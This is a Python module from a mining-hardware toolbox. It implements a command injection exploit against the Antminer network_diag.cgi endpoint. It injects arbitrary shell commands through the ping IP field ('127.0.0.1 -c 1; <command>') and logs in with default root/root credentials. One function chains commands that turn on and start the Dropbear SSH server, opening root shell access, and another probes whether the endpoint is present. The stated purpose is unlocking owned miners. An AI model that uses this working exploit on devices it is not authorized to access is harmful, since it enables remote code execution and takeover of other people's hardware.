# SPDX-FileCopyrightText: 2026 D-Central Technologies <dev@d-central.tech>
# SPDX-License-Identifier: GPL-3.0-only

"""Network diagnostics command injection - ping/traceroute/nslookup vector.

The stock Antminer network_diag.cgi passes user input DIRECTLY into
ping/traceroute/nslookup commands with zero sanitization:

    ping ${ant_ipaddress} -c 6

This is a more reliable injection vector than hostname injection because:
  - It executes INLINE (not deferred via config file sourcing)
  - It does NOT trigger a network reconfiguration or reboot
  - The CGI returns command output, so we get feedback
  - It is strongly evidenced for generic stock Bitmain and stock Zynq paths

Source: Bitmain Antminer_firmware repo
  meta-antminer/recipes-bitmianer/lighttpd/lighttpd-1.0/www/cgi-bin/network_diag.cgi

The CGI reads POST body: _ant_type=ping&_ant_ipaddress=<PAYLOAD>
URL-decodes %7C to | (pipe), %3B to ; (semicolon), etc. before execution.

D-Central Technologies, 2026

Important: stock S21 and other Amlogic targets remain an evidence gap until the
local firmware corpus or live lab work confirms endpoint presence and behavior.
"""

from __future__ import annotations

import httpx

from dcent_toolbox.utils.logging import log


async def network_diag_injection(
    ip: str,
    command: str,
    username: str = "root",
    password: str = "root",
    timeout: float = 30.0,
) -> tuple[bool, str]:
    """Execute a command via network_diag.cgi ping injection.

    The _ant_ipaddress field is passed unsanitized to `ping $value -c 6`.
    We inject via: 127.0.0.1 -c 1; <our_command>

    Args:
        ip: Target miner IP.
        command: Shell command to execute.
        username: Web UI username (default: root).
        password: Web UI password (default: root).
        timeout: HTTP request timeout.

    Returns:
        (success, response_text) — response_text contains command output.
    """
    # Payload: terminate ping args cleanly, then run our command.
    # `ping 127.0.0.1 -c 1; <command>` — ping completes fast, then command runs.
    payload = f"127.0.0.1 -c 1; {command}"

    url = f"http://{ip}/cgi-bin/network_diag.cgi"

    try:
        async with httpx.AsyncClient(timeout=timeout) as client:
            resp = await client.post(
                url,
                # POST body is URL-encoded form data: _ant_type=ping&_ant_ipaddress=<payload>
                data={
                    "_ant_type": "ping",
                    "_ant_ipaddress": payload,
                },
                auth=httpx.DigestAuth(username, password),
            )

            if resp.status_code == 200:
                return True, resp.text
            else:
                return False, f"HTTP {resp.status_code}"

    except httpx.ConnectError:
        return False, f"Cannot connect to {ip}:80"
    except httpx.TimeoutException:
        # Timeout may mean the command is running (e.g., dropbear keygen)
        return True, "Request timed out — command may still be executing"
    except Exception as e:
        return False, f"Injection failed: {e}"


async def enable_ssh_via_ping(
    ip: str,
    username: str = "root",
    password: str = "root",
) -> tuple[bool, str]:
    """Enable SSH (Dropbear) on a locked stock miner via ping injection.

    This is a strong remote unlock candidate for stock Zynq firmware,
    including many July 2019+ paths where hostname injection and direct
    upgrade uploads fail. Stock S21 and other Amlogic targets still require
    explicit proof before being treated as generally supported.

    The command:
      1. Enables dropbear auto-start (sed NO_START=1 -> NO_START=0)
      2. Creates host key directory
      3. Generates RSA host key (if missing)
      4. Starts dropbear on port 22

    All commands are chained with ; and run inline in the CGI process.
    No reboot is triggered.
    """
    ssh_cmd = (
        "sed -i 's/NO_START=1/NO_START=0/' /etc/default/dropbear 2>/dev/null; "
        "mkdir -p /etc/dropbear; "
        "[ -f /etc/dropbear/dropbear_rsa_host_key ] || "
        "dropbearkey -t rsa -f /etc/dropbear/dropbear_rsa_host_key 2>/dev/null; "
        "/usr/sbin/dropbear -p 22 2>/dev/null; "
        "echo SSH_ENABLED"
    )

    success, output = await network_diag_injection(ip, ssh_cmd, username, password)

    if success and "SSH_ENABLED" in output:
        return True, "SSH enabled via network_diag ping injection"
    elif success:
        # Command may have run but SSH_ENABLED marker not in output
        # (could be buried in ping output)
        return True, "Ping injection executed — SSH may be starting"
    else:
        return False, output


async def check_diag_endpoint(
    ip: str,
    username: str = "root",
    password: str = "root",
) -> bool:
    """Check if the network_diag.cgi endpoint exists and is accessible."""
    try:
        async with httpx.AsyncClient(timeout=5.0) as client:
            # Send a benign ping to 127.0.0.1 to test the endpoint
            resp = await client.post(
                f"http://{ip}/cgi-bin/network_diag.cgi",
                data={"_ant_type": "ping", "_ant_ipaddress": "127.0.0.1 -c 1"},
                auth=httpx.DigestAuth(username, password),
            )
            return resp.status_code == 200
    except Exception:
        return False
